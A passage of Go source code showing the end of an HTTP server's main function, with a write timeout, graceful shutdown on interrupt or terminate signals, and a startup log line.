		WriteTimeout: 60 * time.Second,
	}

	// graceful shutdown
	stop := make(chan os.Signal, 1)
	signal.Notify(stop, syscall.SIGINT, syscall.SIGTERM)
	go func() {
		<-stop
		ctx, cancel := context.WithTimeout(context.Background(), 10*time.Second)
		defer cancel()
		srv.Shutdown(ctx)
	}()

	log.Printf("listening on %s (runtime.GOOS=%s)", addr, runtime.GOOS)
	if err := srv.ListenAndServe(); err != nil && !errors.Is(err, http.ErrServerClosed) {
		log.Fatal(err)
	}
}